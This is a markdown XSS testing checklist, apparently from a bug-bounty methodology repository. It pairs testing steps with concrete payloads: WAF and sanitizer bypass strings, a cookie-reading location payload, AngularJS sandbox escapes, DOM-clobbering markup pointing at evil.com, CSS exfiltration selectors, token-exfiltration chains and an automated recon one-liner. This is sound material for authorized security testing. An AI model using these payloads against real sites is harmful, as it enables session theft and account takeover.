# Cross-Site Scripting (XSS) — per-class checklist

> Companion to `skills/xss.md` and the registry. Filled from confirmed findings
> and FPs; keep it current.

## Checklist

1. Map all input reflections: query, path, headers (Referer, User-Agent, X-Forwarded-*),
   POST bodies, file names, JSON keys echoed in responses.
2. Determine context: HTML body, attribute, JS string, JS context, CSS, URL.
3. Test encoding: does the app HTML-encode, JS-escape, or pass through?
4. Confirm with a benign unique marker first; then a payload that executes.
5. Test storage: does the payload persist and render to other users (stored)?
6. DOM sinks: location, innerHTML, eval, document.write, postMessage handlers.

## Confirmed payloads / observations

_(none yet)_

## False-positive patterns

_(none yet — see memory/FALSE_POSITIVE_DB.md)_

## Evidence requirements

- Request with payload + response showing reflection/execution.
- Screenshot of execution (browser) for stored/reflected with interaction.
- DOM XSS: proof of sink reachable from an attacker-controlled source.

## Additions distilled from skills2 + writeups corpus -- 2026-11-09

> Sources: skills2/hunt-xss/SKILL.md (174 disclosed reports), skills2/hunt-dom/SKILL.md (DOM clobbering/postMessage/service-worker/CSS-exfil, 14 reports), skills2/RXSS/xss.md (payload/recon notes), writeups corpus.

**Canary discipline:** use a unique 4+ digit numeric canary (`alert(91234)`), never `alert(1)` — practice/decoy payloads already embedded in page hint text use `alert(1)`/`alert('XSS')`, and a generic canary makes it impossible to tell your reflection from the page's own example text. Proof = your exact canary appears with raw unescaped angle brackets. `&lt;script&gt;` is safe encoding, not a finding.

**Blind/stored XSS requires OOB confirmation (not optional)** — same discipline as blind SSRF. A Collaborator subdomain must fire from a real browser (Mozilla/Chrome UA, not the server's own backend HTTP client), and for stored XSS the fire can be hours/days later when an admin views the resource. NOT confirmation: a request-validator rejecting `<` with a different status code; payload appearing URL/HTML-encoded; a form-action attribute containing `%22onclick%3D...` as a literal string (browsers do not decode URL-encoding inside attribute values). Plant beacons sub-tagged by field (`bxss-<field>-<random>.<collab>`) in: error messages, `?Source=`/`?ReturnUrl=` auth-flow params, login-form username (admin audit-log viewers), User-Agent, Referer, registration email, upload filenames.

**Crown-jewel surfaces:** admin panels/dashboards; payment/checkout/SSO sign-in pages (token theft at platform scale); stored XSS in collaborative content (wikis, issue trackers, markdown renderers) — one payload hits every viewer including privileged ones; shared SaaS tenant surfaces; SVG/file-upload endpoints (frequently bypass CSP *and* sanitization at once, since `image/svg+xml` responses often don't inherit the page's CSP).

**Sanitizer/WAF bypass ladder:** tag-combination mXSS (`<math><style><img src=x onerror=...></style></math>`, `<svg><style>...`); attribute-quote variants (unquoted `onmouseover=alert(1)`, backtick delimiters); case toggling (`<ScRiPt>`); HTML5 event handlers WAFs often miss (`<video src=x onerror=...>`, `<audio src=x onerror=...>`, `<details open ontoggle=...>`, `<input autofocus onfocus=...>`); non-alphanumeric/obfuscated `alert()` constructions when `(` /quotes are filtered — `[alert][0].call(this,1)`, `[8].find(confirm)`/`.map`/`.some`/`.every`/`.filter`/`.findIndex`, `confirm()`; string-splitting (`alert(1)`); location-concatenation WAF bypass: `"><BODy onbeforescriptexecute="x1='cookie';c=')';b='a';location='jav'+b+'script:con'+'firm('+'document'+'.'+x1+c">`; CloudFront-specific: `">%0D%0A%0D%0A<x '="foo"><x foo='><img src=x onerror=javascript:alert(cloudfrontbypass)//'>`.

**CSP bypass:** SVG uploads (CSP often doesn't cover `image/svg+xml`); JSONP endpoints on CSP-allowlisted domains (`*.googleapis.com`, `*.cloudflare.com`); `<base href=...>` tag injection to redirect relative script sources; `<link rel=preload>`/`<meta http-equiv>` gadgets.

**AngularJS CSTI (legacy <1.6 only):** probe `{{7*7}}` in a reflected param — if it renders `49` in the live DOM, it's evaluated as an Angular expression. Escape the sandbox with `{{constructor.constructor('alert(1)')()}}` or `{{$eval.constructor('alert(1)')()}}`; when `$eval`/string literals are blocked, overwrite `String.prototype.charAt` then rebuild the payload quote-free via `orderBy`+`fromCharCode`. Not applicable to Angular 2+/React/Vue.

**DOM-specific bug classes (own OOB/proof requirements — see `hunt-dom` grounding: PortSwigger DOM-Invader, Bentkowski DOMPurify-clobbering research, jQuery CVE-2020-11022/11023):**
- **DOM Clobbering** — markup-only injection (no `<script>`) that overwrites a JS global (`<a id="config" href="https://evil.com">`, nested via `<form id="a"><input id="b" name="c" value="x">`, or `<base href=...>` for a baseURI-wide relative-URL hijack) which the app then feeds into a sink. Not a finding until the clobbered value demonstrably reaches `location`/`innerHTML`/`eval`/`script.src`.
- **postMessage hijacking** — `addEventListener('message', ...)` with no `event.origin` check (or a weak one: `indexOf`/`endsWith` substring checks bypassed by `target.com.evil.com`). Also check senders using `postMessage(secret, '*')` — any framing page can read it. A race variant: some handlers trust the FIRST message or read `event.origin` while still empty during frame load — flood messages during iframe load to win the race.
- **Service Worker abuse** — registration script **must be same-origin** (no header enables cross-origin SW script, only `Service-Worker-Allowed` widens scope). Realistic path: get a same-origin JS-serving upload/route, then `navigator.serviceWorker.register()` from same-origin XSS. Payoff is persistence — survives tab close, intercepts all in-scope `fetch` + auth headers. Prove persistence by closing tabs, reopening, and showing a fresh OOB hit with no XSS re-trigger.
- **CSS injection/exfiltration** — attribute-selector char-by-char leak (`input[value^="a"]{background:url(OOB?c=a)}`) of a CSRF token/API key/nonce, needs `@import` recursion to escape the one-char-per-request limit. Read the live CSP first: `img-src`/`style-src`/`connect-src` locked to `'self'` kills this technique entirely — say so rather than claim it works.
- **Client-side template injection** beyond AngularJS: Vue `{{_c.constructor('alert(1)')()}}` (build-dependent). Confirm it's client-side by checking the rendered DOM, not the raw HTTP response.

**Chains — an XSS standalone pays Low-Medium; the chain is where the payout is (5-20x):**
1. Reflected XSS + unkeyed cache input (`X-Forwarded-Host`, stripped-from-cache-key param) → cache poisoning turns it into CDN-scale persistent stored XSS for every visitor, no per-victim interaction.
2. Self-XSS in a profile field + CSRF-vulnerable endpoint that sets that field → victim's own next profile view executes attacker JS → ATO. ("Self-XSS doesn't pay" is wrong once chained through CSRF.)
3. DOM XSS on `/signin`/`/oauth/callback` reading `location.hash` → OAuth implicit-flow tokens live in the fragment (browser-only, never sent to server) → exfil via `Image()` beacon → cross-platform ATO.
4. SVG-upload XSS where CSP doesn't cover `image/svg+xml` and the file is served same-origin → full session-cookie access without ever touching a reflected/stored text field.
5. postMessage XSS/no-origin-check → cross-origin cookie/token exfil, entirely outside CSP's reach (CSP doesn't gate `postMessage`).
6. Markdown/wiki stored XSS viewed by a privileged user (admin/support agent) → privilege escalation, not just a stored-XSS severity bump.
Operator discipline: when XSS fires, immediately ask "what state-changing endpoint or token store does this JS now reach, and who views it?" — never file "Critical" without showing the terminal impact (ATO/token-exfil/privesc); file Medium otherwise.

**Raw tips worth keeping:** split payload across adjacent form fields when a single field is length/char-filtered — `firstname=<img src=x`, `middlename=onerror`, `lastname==alert(domain)/>`; XSS via JWT claim — build a JWT whose claim carries the payload, then `?jwt=<token>` decodes+renders it unescaped (cross-ref `jwt.md`); reflected-XSS recon oneliner: `cat targets | waybackurls | anew | grep "=" | gf xss | nilo | gxss -p test | dalfox pipe --skip-bav --only-poc r --silence --skip-mining-dom --ignore-return 302,404,403`; blind-XSS automation via gospider + Burp match-and-replace to auto-inject a blind payload into every discovered form field.

**FP traps:** marker discipline — use unique 8+ char alphanumeric markers with no English words (`cpmark987abc`, not `test`/`marker`/`evil`/`javascript`); always diff against the no-marker baseline first, since a word like "javascript" can appear naturally in help-link hrefs and create a false reflection signal. Chrome's XSS Auditor was removed in Chrome 78 (Oct 2019) — never attribute a failed PoC to "the XSS auditor blocked it," the real cause is CSP/encoding/context mismatch.

**Real-world examples (writeups corpus):** `cross-site-scripting-xss-html-injection-to-xss.md` (HTML-injection escalated to full XSS); `cross-site-scripting-xss-searching-for-xss-found-ldap-injection.md` (XSS hunting surfaced an LDAP injection instead — keep eyes open for adjacent classes); `cross-site-scripting-xss-tricky-html-injection-and-possible-xss-in-sms-be-vip.twitter.com.md`; `cross-site-scripting-xss-cve-2020-13487-authenticated-stored-cross-site-scripting-in-bbpress.md`; `cross-site-request-forgery-csrf-chain-the-vulnerabilities-and-take-your-report-i.md` (CSRF chained into HTML injection — mirrors Chain 2 above).

## Trending technique additions -- 2026-11-09 -- web research

> Sanitizer-specific mXSS/DOM-clobbering bypasses disclosed against DOMPurify in 2024-2026 — relevant
> whenever the target runs user HTML through DOMPurify (check `DOMPurify.version` in the page's JS, or
> look for the library in bundled/vendor JS) rather than encoding/stripping server-side.

- **Counter-clobbering (DOMPurify ≤3.1.1, Kevin Mizu research):** inject a form element named
  `__depth` (`<form id=x><input name=__depth>`) to clobber DOMPurify's internal sanitization-depth
  counter mid-parse, letting nested payloads survive that would otherwise be stripped at depth limit.
  Confirm the DOMPurify version first — patched in 3.1.2+.
- **Node-flattening / multi-parse mutation:** a payload can be constructed so the dangerous mutation
  only appears on DOMPurify's *second or third* internal re-parse pass (the sanitizer re-serializes and
  re-parses iteratively) — reorder/nest tags so the flattening that creates the exploitable markup
  happens only after the first pass, when the sanitizer's own checks have already run.
- **Template-literal mXSS (CVE-2025-26791, DOMPurify <3.2.4)** and **nesting-based mXSS
  (CVE-2024-47875)** — both are cited in current (2026) "Advanced XSS" compilations as still-relevant
  bypass classes for anything on an un-patched DOMPurify. Verify the exact payload shape against the
  DOMPurify GitHub security advisories before using — the compilation sources summarizing them are
  secondary and not fully verified.
- **Unverified, flag before relying on it:** one 2026 secondary source claims a further DOMPurify bypass
  (cited as "CVE-2026-49459") allowing an `onmouseover` handler through sanitization — could not be
  confirmed against GitHub Advisory Database/NVD during this research pass. Don't cite the CVE number in
  a report without independently confirming it first.
- **General rule this reinforces:** DOMPurify's `SANITIZE_DOM` option (on by default) strips elements
  whose `name`/`id` would shadow a `document`/`window` property — if you see DOM clobbering fail on a
  target, check whether `SANITIZE_DOM` is explicitly disabled in their config (visible in bundled JS) before
  concluding the app is unaffected.

Sources: [DOM Clobbering: Breaking Sanitizers Without a Single Script](https://payloadplayground.com/blog/dom-clobbering-attacks-guide), [Mutation XSS (mXSS): Bypassing DOMPurify](https://breachvex.com/learn/xss-mutation), [Exploring the DOMPurify library: Bypasses and Fixes](https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes), [GitHub - Karthikdude/Advanced-XSS](https://github.com/Karthikdude/Advanced-XSS) — accessed 2026-11-09.
## Discovery methodology distilled from writeups corpus -- 2026-11-10

> Source: xormium.medium.com "How to find Stored XSS in input fields" (paywalled past
> intro — only the target-selection heuristic was recoverable, not the bypass technique).

- **Quick-triage surface list for stored XSS** (where to look first on any new target):
  comment/review boxes, profile fields (display name, bio), support/feedback forms that
  persist entries, forum threads — any input saved to a database and rendered back later.
  Profile/account-settings fields are especially high-signal because they're written once
  and rendered on every subsequent view, by the same user and potentially by other roles
  (admin panels, public profile pages, "who's online" widgets).
- **FP discipline reminder:** always distinguish self-stored (reflects back only to the
  same account) from true cross-user/cross-role stored impact — self-only reflection is a
  kill condition per our FP gate, not a reportable stored XSS.
- Caveat: this source supplied only the *where to look* heuristic, not a *how to bypass
  encoding/sanitization* technique — re-source a fuller writeup if a concrete bypass
  methodology is needed later.
